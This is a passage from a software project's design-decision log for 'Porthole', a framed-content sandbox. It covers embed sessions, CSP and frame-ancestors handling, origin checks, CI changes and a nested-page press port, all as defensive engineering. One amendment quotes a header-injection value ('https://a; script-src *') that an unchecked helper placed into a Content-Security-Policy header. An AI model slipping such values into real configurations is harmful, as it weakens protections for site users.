- *An outer page framing content directly*: a site can if it has an address. The host's route that
  mints embed sessions bounds that (the host's to say: same-site entry only, say); if one does, it
  gets what the outer page gets, no channel. Author script can still `postMessage` to its parent or
  `top`, as any framed page can: the author's own word, about a public page, which the embedding
  site must treat as untrusted.
- *Partitioned cookies*: keyed to the embedding site (CHIPS), shared with nothing; `HttpOnly`,
  `__Host-` (host-only: never `Domain=`, so never the outer page's or a sibling label's, P101).
- *Signed-in content made frameable*: the risk this entry is built against. `*` follows only the
  signed flag, which only `issue` given `embed` mints, where the host opted in; every other session
  is pinned unchanged by test, on the same server, while an embed session of the same artifact
  exists. The host must keep its other routes from minting `embed`.

**Rejected.**
- *`framedBy: ["*"]`*: it widens every session, readers' included.
- *The outer page as a host origin (`appOrigins`)*: a message channel to audit, and nothing to
  offer that needs one now.
- *Refusing a parent that isn't the outer page by `ancestorOrigins`*: Firefox masks it (P141).
- *Every document kind*: a served shell waits for its host to send content and the proxy says
  `ready` to its parent; neither has anything to show with no host.

**Tested.** `test/embed.test.ts`: `embed` refused without `embeds` (or with `embeds: false`), with a
viewer, a level or a user, unless `true`, for url mode, a nested display, a served shell and the
proxy, at a clean address and at the door; issue mints no door and says `reports: false`; the host
kit takes it only where it opted in. The flag can't be stripped from an embed session or added to a
public one (401, the server's list), a good session under the other name opens nothing, a changed
sealed address opens nothing, and with `embeds` off an embed session's cookie and address open
nothing. **The bound**: 23 kinds of answer (a page's ticket and cookie reload; two file sets', one
with its own frames: ticket, page at its base, script, file, missing file, renewal, renewal from
elsewhere, asset, missing asset; the host's refusal; a version gone; ended access) under an embed
session say `*` and name no host (`"origins":[]`, `data-porthole-hosts="[]"`), and the host's check
is told `embed` every time; the same under a public session and a viewer's session never say `*`
and are, evened out for sealed addresses and their ends, byte for byte what a server without
`embeds` answers; a member's session answers the same before an embed session of the same artifact
exists and after, interleaved; with both cookies sent the member's session is served. Cookies of
both kinds are host-only (`__Host-`, never `Domain=`; none on loopback http either). `statusPage`
and `doorStatusResponse` with `embed`: `*`, no host, a script that tells no parent. Taking `*` to
every session fails three of these. `test/shell.test.ts`: a hostless plan in a frame asks nothing,
sets no timer and ends with no host at once, and its one `post` and the annotation and find reports
are held. `leak/served/embed.spec.ts` (a foreign site framing a page that is no host, framing the
content; Chromium here, WebKit and Firefox in CI): `[embed.loads]`; `[embed.unheard]` (the outer
page's and the site's host words: a document to draw, a theme, answers to the shell's requests, all
dropped); `[embed.untold]` (neither hears a Porthole word, and the handshake ended `"none"` at once);
`[embed.no-escape]` (no window, no top navigation, no link out, no self-navigation to another
label); `[embed.reader-unframeable]` (a public and a viewer's session refused below the site, with or
without the outer page; shown below the host). **The negative controls**: `embed-ancestors`
(harness: every answer `*`) fails `[embed.reader-unframeable]`; `embed-handshake` (a hostless plan
asks and posts) fails `[embed.untold]`; `embed-origins` (the origins check skipped for a hostless
plan) fails `[embed.unheard]`; each exactly that probe on Chromium.

**Revisit when** an embed needs a host function (then the outer page becomes a narrow host, with
its own entry), auto-height needs a word to the embedding site, or browsers give a policy for the
parent alone.

## P144 · 2026-11-10 · After the audit of 0.14.17 and 0.14.18: `framedBy`'s default path byte for byte, the nesting it is for, origins compared as browsers serialize them · Accepted; amended by P145

Amends P141 (its decision 1's "byte for byte", its decision 3 and its "What it re-opens"). From
Ferryman's audit of 0.14.17 (P141) and 0.14.18 (P142): no P0 and no new egress; four findings, all
fixed here.

**Context.**
1. *(P1) The default path's scripts.* Without `framedBy`, every `frame-ancestors` and every
   behaviour was 0.14.16's, but the status, entry and door pages' scripts and the nested page's
   shell carried P141's `strict` branch on every path, unused there, so their bytes and their
   `script-src` hashes changed. P141's decision 1 and 0.14.17's changelog said every response was
   as before, byte for byte.
2. *(P2) The nesting P141 is for.* P141's "What it re-opens" and THREAT_MODEL described an outer
   page that frames content directly. In the nesting it was made for (the outer page, then the app's
   page, then content), content is a descendant of the outer page: it can `postMessage` the outer
   page and every frame in its tree, and learn the outer page's origin (measured in Chromium and
   Firefox). No header stops that, as none stops a frame posting the other frames of its page (S7).
3. *(P3) The host-origin check compared strings.* `https://app.example.com:443` as `framedBy`
   beside `https://app.example.com` as a host origin passed (and the reverse): one origin named as
   both a host and an outer page, which decision 3 refuses. Only narrower in effect (the host's own
   pages turned strict), but not what was said.
4. *(P3) ADOPTING's nested-page rows.* The page's, its files' and an ended token's
   `frame-ancestors` lacked `<framedBy>`: a content Worker copied from them shows a blank frame below
   the outer page.

**Decision.**
1. **Without `framedBy` (and without an embed, P143), 0.14.16's scripts, byte for byte.** Each of
   the four scripts comes in two: 0.14.16's, and a strict one (0.14.17's, unchanged) for a page
   whose `frame-ancestors` names anyone beyond its host origins (`framedBy`, or an embed's `*`). The
   status and entry pages load 0.14.16's from `/__porthole/status.js` and `/__porthole/enter.js` as
   before, and a strict page loads `/__porthole/status-strict.js` or `/__porthole/enter-strict.js`
   (all four served on every content origin); a door, a door that doesn't open and a relay's status
   page carry 0.14.16's inline (under its hash as before) or the strict one under its own; a nested
   page's shell runs 0.14.16's runtime unless it is given `framedBy`. So without `framedBy` every
   response is 0.14.16's again, byte for byte, as P141 said; with it, 0.14.17's, but for the two
   strict pages' script address.
2. **The nesting, said.** THREAT_MODEL §6 "What every host must do" and S7, P141's entry in it, and
   ADOPTING's `framedBy`: the outer page's authors must check `event.source` and `event.origin` in
   every message listener, on the outer page and in each of its frames, taking a message only from
   the window and origin they expect; and S7's rule (a page's egress is the union of its frames')
   now covers the outer page's frames: what content was given can be handed to any frame the outer
   page shows, and that frame's network becomes content's way out. Porthole can hold neither: both
   are the outer page's.
3. **Origins compared as browsers serialize them.** `normalOrigin` (scheme and host lowercase, an
   `http`/`https` default port dropped) before every comparison of `framedBy` with the host origins
   (`createServer`, so the host kit; `statusPage`, `doorResponse`, `doorStatusResponse`,
   `nestedShellCsp` and `nestedShellResponse`; `frameShellScript`), and for an outer page named
   twice (kept once, as first named). Inputs are still held to P141's exact, lowercase forms: this
   only catches two spellings of one origin.
4. **ADOPTING's three nested-page rows name `<framedBy>`.**

**Rejected.**
- *One script per page that reads its strictness from the page (0.14.17's)*: its bytes, and so
  its hash, change for every host so that one that names an outer page has the check.
- *A strict page's status and entry scripts inline, under their hash*: those pages' policy is
  `script-src 'self'`; changing it for the strict path is wider than two addresses.

**Tested.** `test/framed-by.test.ts`: the four scripts pinned to 0.14.16's sha256 (from
`git show v0.14.16:…`): `/__porthole/status.js`, `/__porthole/enter.js`, the door's and the inline
status script's `script-src`, the nested shell's runtime and its script for a fixed plan, from the
helpers and from a server without `framedBy` (its 404 and used ticket load `status.js`, its entry
page `enter.js`, its door and nested shell carry 0.14.16's); with `framedBy` the strict pages load
the strict addresses, which carry the check, and the old addresses still serve 0.14.16's. P141's
negative control now runs the strict script for a strict page and 0.14.16's for its control.
Origins: `normalOrigin` and `includesOrigin` (default ports, case, IPv6, another port, a desktop
scheme); `createServer` and the host kit refusing a host origin as `framedBy` with or without
`:443`, either way round (and `http://localhost` beside `:80`), taking another port; the helpers
and `frameShellScript` refusing it; an outer page named with and without `:443` named once.
`leak/served/framed-by.spec.ts` and the served suites over the status, entry and door pages and
the nested shell pass unchanged on Chromium.

**Revisit when** a host needs a strict page's script at the old address, or browsers give a policy
for the parent alone.

## P145 · 2026-11-10 · After the audit of 0.15.0: "byte for byte" said as it holds, embeds never from `access`, what an embed page learns, origins' ports · Accepted

Amends P143 (its decision 3's "as before, byte for byte", and its host duties) and P144 (its
decision 1's "every response is 0.14.16's again", and its decision 3's "P141's exact forms"). From
Ferryman's audit of 0.15.0 (P143, P144): no P0, no escape, no new egress, and no way found for an
embed session's `*` to reach another session; one P1 (by the rule that any default-path byte change
is at least P1; P3 on its own) and three P3s, all fixed here.

**Context.**
1. *(P1 by rule, P3 on its own) "Byte for byte".* P144 #1 ended "without `framedBy` every response
   is 0.14.16's again, byte for byte"; 0.15.0's CHANGELOG said "the default path is 0.14.16's
   again", and P143 #3 and its CHANGELOG line "every other session's answers are as before, byte
   for byte". Every header held (every CSP, `frame-ancestors`, `script-src` hash, cookie and cache
   header) and so did the four scripts P144 pinned. The bodies of the documents that inline the
   shell runtime did not: a served shell, an artifact page, a file set's pages, the MCP Apps proxy
   and the nested page carry P142's changes (0.14.18) and P143's `hostless` branches (0.15.0). Those
   branches are inert where a plan names a host (`createServer` refuses empty `hostOrigins`), and no
   hash covers the runtime (`'unsafe-inline'`), so nothing a browser does changed; the claim did.
   P143's bound test compares with a 0.15.0 server without `embeds`, which carries the same runtime,
   so it could not see this.
2. *(P3) The kit's `embeds` said "whether `access` may answer an embed grant".* `access` answers
   the kit's reader issue endpoint and a clean address's resolve, which ADOPTING and THREAT_MODEL
   say must never mint `embed`, and the kit's test minted it there. A host that followed the kit's
   doc made signed-out readers' frames hostless and frameable by any site (nothing signed-in rode
   along: `checkGrant` refuses a viewer, level or user with `embed`).
3. *(P3) An embed page learns where it is embedded*, which P143 didn't say beside "the embedding
   site sees the page load".
4. *(P3) Ports.* `framedByProblem` (and `hostOriginProblem`) took `:0`, `:99999` and `:0443`, and a
   host the URL parser rewrites (`https://0x7f.0.0.1` is `https://127.0.0.1`). Each failed closed (a
   source that matches nothing, or a stricter page), but P144 said inputs are held to exact forms.
5. *(P3) A control's probe failed at an unmarked step.* Under `embed-origins`, `[embed.unheard]`
   once failed at "the embedded page shows" instead of its verdict (Chromium, a loaded box), so the
   runner counted it as not failing by its probe. The cause: the shell draws one document
   (`render` runs once), and the hostile outer page says a document every 100 ms. A weakened shell
   that hears that word before its own document has loaded draws the word instead of the page
   (`#taken`, no `#content`), and the step before the verdict waited 5 s for `#content`. Reproduced
   on Chromium and Firefox by delivering the document in two parts: both failed "unmarked: Error:
   the embedded page shows".

**Decision.**
1. **Said as it holds.** Without `framedBy` and an embed, every header and the status, entry and
   door pages' scripts and the nested page's shell are 0.14.16's, byte for byte; the shell runtime
   that served documents inline is 0.15.0's: P142's changes and P143's `hostless` branches, inert
   where a plan names a host. Every other session's answers are, byte for byte, what the same server
   without `embeds` answers. THREAT_MODEL's status line, S4 and 0.15.0's CHANGELOG lines say so.
   The runtime is not moved again: splicing `hostless` into embed documents alone (as P144 did for
   `strict`) would make the claim true against 0.14.18 only, not 0.14.16, for a third runtime
   variant. Instead **its bytes are pinned** (`SHELL_RUNTIME`, `ANNOTATE_RUNTIME`, `FIND_RUNTIME`,
   `USE_RUNTIME`, `LEGACY_GLOBALS_RUNTIME` by sha256): a change to them fails a test, so the next
   release says it rather than asserting it away.
2. **Embeds never from `access`.** The host kit refuses an `access` answer that carries `embed`,
   whatever `embeds` says: 409 `refused` from its issue endpoint and a clean address's resolve, and
   a clean address's tab gets the kit's 409 page (`enterBy` refuses it, as before). A host mints an
   embed session from a route of its own with `host.server.issue(instance, { anonymous: true,
   embed: true })`, which needs `embeds: true`. `ContentHostOptions.embeds` and `access` say so.
3. **What an embed page learns, said** (THREAT_MODEL S4, ADOPTING `embeds`). Measured in Chromium,
   Firefox (155) and WebKit: the content document's request carries the outer page's address as
   `Referer` (its origin, under the default referrer policy; Firefox 155 also sends it as `Origin`, Chromium
   and WebKit send no `Origin`; Ferryman's recheck of #129),
   `document.referrer` is the same, and `location.ancestorOrigins` lists the outer page and the
   embedding site. A page with any egress can send that out. Porthole's served documents send no
   `Referer` of their own (`no-referrer`), which doesn't hide what the page reads.
4. **A port is 1 to 65535, in plain decimal; an `http`/`https` host is as the URL parser gives
   it.** `hostOriginProblem` and `framedByProblem` refuse `:0`, `:00`, `:65536`, `:99999`, `:0443`,
   and a host like `0x7f.0.0.1`, `0177.0.0.1` or `127.1`; so `createServer`, the host kit and every
   helper that takes host origins or `framedBy` throw on them. A default port (`:443`) is still
   taken: browsers drop it and P144 compares it so; refusing it in a patch release would break a
   working config.
5. **The probe judges, not the step before it.** `[embed.unheard]` waits for the page to have
   loaded, its own `#content` or a word's `#taken`, and leaves which one to its verdict. Its
   documents now arrive in two parts (the shell's script, then the rest 1.5 s later), so the words
   reach the shell before its document loads every time, not only on a loaded box: the probe covers
   the early words too, and `embed-origins` fails it with the page taken over (`taken: true`,
   `content: false`), on every engine.

**Rejected.**
- *Requiring `new URL(origin).origin === origin`* (the audit's suggestion): it refuses `:443` too,
  which 0.15.0 takes for host origins and `framedBy` alike (P144's tests); a patch should not break
  a working config. The rule above refuses everything else it would.
- *The kit dropping `embed` from an `access` answer and issuing a public session*: a host that
  meant an embed would get a reader's frame without a word; a refusal says it.
- *Running `embed.spec` on Firefox and WebKit through a workflow change*: CI's `loopback` job runs
  every spec (`testMatch: **/*.spec.ts`) on `chromium`, `chromium-oopif`, `webkit` and `firefox`,
  and `controls-shard` runs every control on `chromium`, `webkit` and `firefox`; 0.15.0's CI ran
  `embed.spec` on all three. Only P143's local run was Chromium alone.

**Tested.** `test/framed-by.test.ts`: the served shell runtime's five parts pinned to 0.15.0's
sha256, three of them shown not 0.14.16's (and `use`, `legacy` the same), and on a server without
`framedBy` or `embeds` an artifact page carries the `hostless` line with a plan naming its host
origins; Ferryman's edges probe: thirteen origins (`:0`, `:00`, `:65536`, `:99999`, `:0443`,
`:08443`, a host origin with `:0443`, `http://localhost:0`, `http://127.0.0.1:65536`,
`0x7f.0.0.1`, `0177.0.0.1`, `127.1`, `203.0.113.07`) refused by `createServer`, the host kit,
`statusPage`, `doorResponse`, `doorStatusResponse`, `nestedShellCsp` and `frameShellScript`; the
audit's refused forms (a host origin with or without `:443`, a trailing dot, userinfo, Unicode, case,
a path, `http:` off loopback, `ferry://App`) still refused; ports 1, 8443, 65535, a default port, an
IPv4 address and loopback http taken; a host origin's port held the same; `embeds: "true"` throws.
`test/origins.test.ts`: `hostOriginProblem` on the same ports and hosts, custom schemes included.
`test/embed.test.ts`: the kit refuses `access` answering `embed` at its issue endpoint, a clean
address's resolve (409 `refused`) and its tab (409, no redirect), with `embeds` absent, false and
true, and issues a public grant from the same routes; `host.server.issue` mints the embed only with
`embeds: true`. Taking the kit's check out fails the refusal test. `leak/served/embed.spec.ts`
passes on Chromium, Firefox and WebKit, and `embed-ancestors`, `embed-handshake` and `embed-origins`
each fail exactly their probe on all three. The old spec with its document in two parts failed
`embed-origins` unmarked on Chromium and Firefox; this one fails it by the probe.

**Revisit when** the runtime pin changes (say what changed), a host needs `embed` from a reader's
route (then it needs its own entry, never `access`), or a browser stops exposing
`ancestorOrigins` to a framed page.

**Amended in 0.15.3, after the audit of 0.15.1 (N1): the helpers that take host origins check
them.** Decision 4 says every helper that takes host origins or `framedBy` throws on a bad one.
For `framedBy` that held (`ancestorsOf`). For host origins it held in `createServer`, the host kit
and `frameShellScript`, and not in four helpers a content Worker of a host's own calls itself:
`statusPage`, `doorResponse`, `doorStatusResponse` and `nestedShellCsp` took `hostOrigins` as they
came, so `https://app.example:0` passed and `"https://a; script-src *"` went into the
`Content-Security-Policy` header as written. What they are given is the host's own configuration,
not content's, so nothing reached them that a host didn't write; the claim was wrong, and a header
built from an unchecked string is not something to leave. Each now runs `hostOriginProblem` over
every origin and throws a `TypeError` naming itself (`doorResponse: hostOrigins: …`), with
`frameAncestors` given or not; an embed's status pages name no host and check none. And the
exported `isHostOrigin` now says no to what `hostOriginProblem` refuses (`:0`, a port past 65535 or
with a leading zero, a host the URL parser rewrites): it tested the shape alone. `test/origins.test.ts`.

## P146 · 2026-11-10 · CI's full set runs before a release, not on every push · Accepted

Amends P096 (its decision 4: what a push runs; its decision 6: the shards run by hand) and P097
(its decision 1: which run the gate takes). From the owner's direction (xxchan, 2026-11-10:
Porthole's tests cut to what is needed or made cheaper; Raft's Artifacts are the real-world check;
the security tests are worth keeping; the heavy suites only at a release is fine) and the CI cost
review that moved CI to GitHub's runners (#130).

**Context**, measured on 2026-11-03T16:00Z to 11-10T16:00Z (Blacksmith's 4-vCPU runners, each job
rounded up to a minute):
- 94 ci.yml runs (57 pull requests', 35 pushes to main, 2 by hand) and 14 releases: 36,789 runner
  minutes. The controls were 31,760 of them (86%), the loopback suites 3,756, prod-shape 830, the
  examples 324, the checks 119.
- One whole run is about 420 minutes: the controls 370 (12 shards of 25 to 35), loopback 36 (the
  headless shell 11, full Chromium 2, WebKit 12, Firefox 12), prod-shape 8, the examples 3, the
  checks 1 (types, lint, format and the unit tests together are 15 seconds of it).
- The registry has 105 controls. Each is one Playwright run of its specs with one wall out, on one
  engine: 7 seconds (`url-permissions`) to 14 minutes (`nonce`), about two hours an engine (116,
  121 and 124 minutes). 46 of them run the whole of `annotate.spec.ts` or `leak.spec.ts` (226 of
  the 361 minutes), `nonce` 43.
- Every pull request's push and every merge paid all of it; a release needs it once, on the commit
  it publishes.

**Decision.**
1. **ci.yml has two sets of jobs.** The quick set runs on every pull request's push, every push to
   main and by hand: `check`, `examples`, `loopback (chromium)` and `loopback (chromium-oopif)`
   (every spec on Chromium, and the nested page's cases on full Chromium, frames out of process:
   P111). The full set runs only in a run started by hand (`workflow_dispatch`): `loopback
   (webkit)`, `loopback (firefox)`, the twelve `controls (<engine>, k/4)` shards, `controls` and
   `prod-shape`. Each job of the full set carries `if: github.event_name == 'workflow_dispatch'`,
   the one condition a job of ci.yml may carry (P097 had none), and no step that runs the
   project's code is conditional. The two loopback jobs (`loopback`, and `loopback-engines` under
   the same names) have the same steps; a test holds them equal. A run started by hand skips
   nothing, so it is the whole of ci.yml, as every run was before.
2. **A release needs the full run on its commit, as before, and now asks for it.** release.yml's
   gate takes the newest ci.yml run on `main` for the released commit that was started by hand,
   and no other: a push's run (its full set skipped) is no run to it, as a pull request's never
   was. `REQUIRED_CI_JOBS` is unchanged, all twenty jobs by name, and each must have passed in its
   latest attempt, so a run whose full set was skipped fails on each skipped job even if it were
   taken. A release is two commands: `stamp workflow run ci.yml --repo botiverse/porthole` (main's
   head), then `stamp workflow run release.yml --repo botiverse/porthole -f version=X.Y.Z`. The
   gate waits for a full run that is still going (`CI_WAIT_MINUTES`) and, after ten minutes with
   none, says to start one. The gate's permissions stay `contents: read`, `actions: read`: it
   starts nothing itself.
3. **Nothing cancels a run started by hand.** ci.yml's concurrency group is
   `ci-<event>-<ref>-push` for a push (was `ci-<ref>`) and `ci-<event>-<ref>-<run id>` for a run
   started by hand: a newer push still replaces an older push's run on its ref, but neither a
   merge to main nor a second full run started for a newer commit cancels the full run a release
   is waiting for (before, a merge cancelled main's run, and the release of the earlier commit
   with it; Tenny's review of #131 for the second case).
4. **A change to a wall asks for the full set before it merges** (AGENTS.md): a pull request that
   touches isolation, egress, the shell, the focus guard, a probe or a control starts the full
   run on its branch (`--ref <branch>`), since its own CI shows Chromium and no control.
5. **No test was removed.** Looked at for this: the unit tests are seconds for all 60 files, and
   the whole loopback suite is 10 to 12 minutes an engine (652 tests), now run on Chromium per
   push and on the others per release, so removing behaviour tests would save a minute or two of
   a run that is no longer the cost. The behaviour cases share their specs with the probes
   (`annotate.spec.ts`: a hostile page's faked reports beside the markers' placing), and every
   control judges the other tests of its specs too (P096), so a case cut from one changes what 23
   controls check; none was clearly redundant enough to cut without running the suites. The
   candidates, measured on Chromium, are for a change that can run them: `check.spec.ts`'s ten
   presets over every manual example (124 of the suite's 1,240 test-seconds), and the shipped
   probes run again against the strict page, the kit's app, the example app and prod-shape (the
   same walls in each deployment's shape: security, kept).

**Expected**, for the same week's activity: the quick set's four jobs were 1,739 of the minutes
above; 14 full runs are about 5,900; about 7,600 in all, a fifth of 36,789. Full runs on branches
(decision 4) add 420 each. On GitHub's runners the minutes cost nothing; what they save there is
the queue (a full run is 19 jobs at once, a quick one 4).

**Why.** The controls test the tests (PRINCIPLE 6: a wall never seen to fail proves nothing): they
change when a wall, a probe or the registry changes, and what must never happen is a release
whose walls were not seen to fail. That is a property of the released commit, and the gate holds
it there, with the same twenty jobs, by name. Running it 94 times a week to publish 14 commits
bought an earlier answer for the pull requests that touch a wall, at five times the price; those can
ask for it (decision 4). The quick set keeps what a pull request most often breaks in front of its
author: types, lint, the unit tests, the built package, the example app through the adopter's
suite, and every browser spec on one engine in both its builds: about 18 runner minutes, and 12
of waiting.

**Accepted limits.**
- A regression only WebKit or Firefox shows, or only a control sees (a probe gone blind), or only
  prod-shape, is found at the release's full run, or at a branch's, not at every pull request. The
  cost is a fix and another full run; nothing unverified is published.
- The pull request's checks list the full set's jobs as skipped (a matrix job once, under its
  name's template). Skipped is not passed: the gate reads each job's conclusion.
- As P097: the gate is in the file it guards, and stops mistakes, not someone who can push.

**Rejected.**
- *The full set on pushes to main, the quick set on pull requests*: 35 merges a week at 420
  minutes is still 14,700, for commits most of which are never published, and the release's
  answer then arrives after the merge either way.
- *The controls on one engine per push*: a third of 86% is still most of the cost, and the
  controls' per-engine entries (`fails` per engine, `holds`, `measured`) are what the other two
  engines check.
- *A second workflow file for the full set*: two lists of required jobs (or the quick jobs written
  twice), and a gate that reads two workflows' runs; one file with one condition keeps
  `REQUIRED_CI_JOBS` the one list.
- *release.yml running the suites itself* (a called workflow before `build`): the release's run
  would execute the project's browser suites for an hour, a flake would fail the release rather
  than a run one can start again, and the suites could no longer be run without releasing.
- *The gate starting the full run* (`actions: write`): more than the gate needs to read a verdict.
- *A weekly scheduled full run*: with two releases a day it adds nothing; see Revisit.
- *Each control run with its named probes alone* (`--grep`): the controls' cost would fall
  several times over, but P096's "and nothing else" (a control that fails more is a probe that
  depends on something else) would go unchecked. A design question of its own, not a trim.
- *Removing behaviour tests now* (decision 5).

**Tested.** `test/release.test.ts`: the quick set is exactly `check`, `examples`, `loopback
(chromium)`, `loopback (chromium-oopif)`, and the full set the other sixteen; a job's only
condition is the one above, whole; a job that needs one of the full set is of it; the two sets
together are `REQUIRED_CI_JOBS`, each once; the two loopback jobs' steps are equal; no step that
runs code is conditional, none may fail; the concurrency group; the gate's script selects
`workflow_dispatch` and names no other event. `test/release-scripts.test.ts`, against the
simulated API: a run by hand that passed is let through, whatever the commit's push run said; a
push's run alone is "no full ci.yml run", and the jobs are never read; a run whose full set was
skipped names each of the sixteen and stops; the newest run by hand decides; a pull request's is
ignored; a pending one is waited for. `test/controls.test.ts`: the shards and their summary are of
the full set. With the gate taking pushes again, a job's condition removed, or the old concurrency
group, five of these fail.

**Revisit when** releases come less than weekly (add a scheduled full run on main, and let the
gate take it); a release's full run fails on what the quick set could have shown more than now and
then (move that suite or engine into the quick set); GitHub's runners queue a full run for long
(the shard count, `MEASURED`); or the controls are redesigned to run less (the rejected `--grep`).

## P147 · 2026-11-11 · Marks ride the document's scroll: a scroll timeline moves them, not the scroll event · Accepted

Amends P104 (how a mark follows a scroll) and P132. From Raft (xxchan, 2026-11-10, a screen
recording): scrolling a page with comments, the highlight on the commented words and the marker
beside them trail the text and catch up a moment later.

**Context.** The layer is fixed and covers the viewport (P104), and every box in it is placed in
the viewport. A scroll moved the page and not the layer; the runtime heard the scroll event, drew
again in that frame's animation callback, and the boxes were right again. That is as early as a
script can be, and it is late: a browser scrolls on its compositor, and puts frames on the screen
at the new scroll offset before the main thread has run the scroll event for it. In those frames
the words have moved and the boxes have not. No ordering of the script fixes it; only something the
compositor moves with the scroll does.

**Decision.**
1. **One box in the layer holds everything drawn** (marks, markers, the held selection, the
   picking outline and its tag): `.ride`, a child of the layer's shadow root. The layer itself is
   unchanged: fixed, the viewport's size, clipped, its inline style reset at each draw (P104), so
   it still adds nothing to what the page can scroll and nothing of the page's sizes it.
2. **Each box's top is its place in the document down the page**: its top in the viewport plus how
   far the document is scrolled, both read in the one task that draws (`scrollTop` of
   `document.scrollingElement`, through getters taken before content runs, P129). `.ride` is moved
   up by the scroll by a scroll-driven animation: `animation-timeline: scroll(root y)`, one
   keyframe at `translateY(-range)`, where the range (`scrollHeight - clientHeight`, set as
   `--ride` at each draw) is what that timeline runs over. The engine runs it with the scroll, so
   in every frame a box is where its words are.
3. **The scroll event still draws**, as before. For a page scrolled down by its root, that draw
   now writes the places the boxes already have. It is what still moves a mark in a scroller of
   the page's own (an `overflow: auto` element), which no root timeline follows: there a mark
   catches up from the event, as it did everywhere before.
4. **Down the page only.** Sideways a box stays placed in the viewport and follows from the event:
   a document scrolled sideways is rare, its scroll runs the other way where the text does (a
   right-to-left page), and one axis keeps the arithmetic to one number.
5. **Where there is no scroll timeline** (`CSS.supports("animation-timeline: scroll()")`, asked
   once before content runs: Firefox today), and where the root does not scroll (the range is 0,
   the timeline is inactive and moves nothing), every top is the viewport's and the event draws,
   exactly as before this decision.
6. **A mark on something the page keeps in place** (`position: fixed`, or `sticky` while stuck)
   now does the opposite of what the others did: it rides with the document for the frames before
   the event's draw puts it back. Accepted for now: comments on a fixed header are few beside
   comments on the text, and telling them apart costs a computed style up the tree for every mark
   at every draw. **Revisit** with a second, unridden box for such marks if a host reports it.

**What a page can do with it.** Nothing it could not: the layer was always in the page's own
document, where the page can cover it or move it with its ancestors (P104). The animation and its
keyframes are in the closed shadow root's sheet; `--ride` is set on `.ride` there, where no page
style reaches (a custom property inherits into a shadow tree from its host, and `.ride` sets its
own). A page that changes how tall it is between two draws shifts the boxes by the difference
times how far it is scrolled, until the next draw (a mutation, a resize or a scroll): the marks of
its own content, drawn a little off, for a moment.

**Threat.** None opened. No new message, no new reading: the scroll offset was already read for
P132's reports (through the root's box; here through `scrollTop`, the number the timeline uses).

**Revisit when** an engine ships scroll timelines without running them on the compositor (the ride
would then be no better than the event, and no worse); a host needs marks in the page's own
scrollers to ride too (a timeline per scroller, named from the mark's nearest one); or decision 6's
case is reported.

## P148 · 2026-11-11 · A nested page's real presses, told to its shell over a port no content holds · Superseded by P149

Amends P111 (its "Rejected", and item 4 of its "Threat it re-opens"). From Raft (xxchan,
2026-11-11): a page's own button that calls `comments.open`; the host answers with a dialog; the
person cancels it and presses the button again, and nothing happens ("This needs a click"), nor at
the next press; some seconds later it works. Raft's pages are served, not nested: in full Chromium
the host's page sees no press in their frame, and a press there counts only once the host's page
has had no gesture of its own for 5 s (P109). ADOPTING's answer is to nest such pages (P111). But a
nested page had the same dead button, for the 5 s after any gesture (below), so nesting was no
answer to this report until that was closed. This decision closes it; it changes nothing for a
page that isn't nested. Designed on one page first, attacked by Ferryman before any code (his
findings are items 2, 4 and 5 below), accepted by the CTO with the bounds of item 1.

**Context.** P111 takes "the person is in this frame" from the shell's own transient activation
turning on: within the last second, with no trusted press or key on the host's page since. An
activation stays on for about 5 s, so a press in the page within 5 s of the last gesture turns
nothing on, and a press in the page within 5 s of a press on the host's page can't be told from
the page borrowing the host's. P111 accepted that. In use it is a button that does nothing:
`leak/served/nested-press.spec.ts`'s first case, run against 0.15.2, has a press one second after
a press on the host's page refused on full Chromium and on Firefox (the headless shell and WebKit
show the host's page the press on the frame itself, and pass).

P111 rejected "the page's runtime reporting its own gestures (the page's word, in the page's
realm)": the runtime and the content share a document, and whatever the runtime posts to the
shell, the content can post from the same window. That holds for a message to a window. It doesn't
for a `MessagePort` only the runtime holds, carrying an event only the browser makes.

**Decision.**
1. **A port per load, from the shell.** At each `load` of its page's frame the shell makes a
   `MessageChannel`, keeps one end and posts the other to the page (`porthole/shell/press-port`,
   in the shell's own namespace, which it passes neither way). It hears only the port of the
   frame's last load, and forgets what it heard of a press before that load.
2. **The runtime takes it before any content runs, and no content ever holds it.** The first
   listener there is (on `window`, capturing) takes the port from the first message that is the
   browser's own (`isTrusted`), from the parent read at the runtime's start, naming the method,
   with exactly one port, and stops the event there. Every other event of that name is stopped
   too. One that fails a check doesn't use up the one port (a page that dispatches a
   `MessageEvent` of its own before the shell's arrives would otherwise have the real port dropped:
   no press forged, but the feature silently off). The port lives in the runtime's closure.
   Two walls this rests on, both already there, now named as its preconditions:
   `document.open()` takes every listener off a window, the runtime's among them, and a document
   opened and closed again fires the frame's `load` again (measured on Chromium 153 and Firefox
   155, and WebKit here): the runtime's lock on `Document.prototype.open`, `write` and `writeln`
   (there for declarative shadow DOM) is what keeps a page from hearing the port in the runtime's
   place; and a nested page is `sandbox="allow-scripts"`, so every frame of its own is another
   opaque origin, with no unlocked `open` to borrow. If the lock on any of the three couldn't be
   fixed in place, or any built-in this uses is missing, or the plan names no host, **none of it is
   installed**: no port is taken and no press is told, and the host has the shell's activation
   alone, as before.
3. **What is told is that there was a press, and nothing else**: no place, no target, no time. The
   shell notes when it heard it, on its own clock, and tells the host in its state (`pressed`: how
   long ago; `presses`: how many it has heard, so the host knows a new one).
4. **What a press is** (every one the browser's own event, read through getters kept before
   content ran):
   - a mouse going down (`pointerdown`, `pointerType` `mouse`);
   - a finger or a pen coming up (`pointerup`, any other `pointerType`). A finger that scrolls goes
     down too and ends in `pointercancel`: counted as it lands, scrolling the page would open the
     gate for a second. This is HTML's own list of what activates;
   - Enter or Space going down, not a repeat of a held key, on a native control that isn't
     editable: `button`, `summary`, `input` of type button, submit or reset; Enter alone on
     `a[href]`. By tag and type, never `role`, which is the content's word: `role="button"` on a
     text field (or on a custom element around one) would make every space typed there a press,
     and P120's "typing is no press" would be the content's to decide. A custom element is never
     one, so the focus inside its shadow tree, open or closed, tells nothing;
   - a click on such a control (an assistive technology activates a button with a click alone),
     but none while a key is down (from the browser's own `keydown` to its `keyup`, or the next
     press of a pointer): the key's own press was judged as it went down, where it went down.
     Without that, content that moves the focus to its button inside the `keydown` of an Enter
     typed in a text field gets the button a click of the browser's own, the focus on it
     (Ferryman, on the code: measured on Chromium 153 and Firefox 155, and WebKit here); and a
     held key's repeats give a button a click each. Behind it, not the click a form gives its
     submit button for Enter in another of its controls (the two forms read through each
     control's own `form`: a field tied by its `form` attribute is not inside the form's
     element).
5. **The host judges a press told exactly as an activation that turned on.** For a second
   (`SHELL_GESTURE_MS`), a move of focus into the frame, or a `comments.open`, is the person's,
   **with no trusted press or key on the host's page since** (the design page had this signal
   need no quiet host; it keeps one, which costs the case this is for nothing: the dialog's
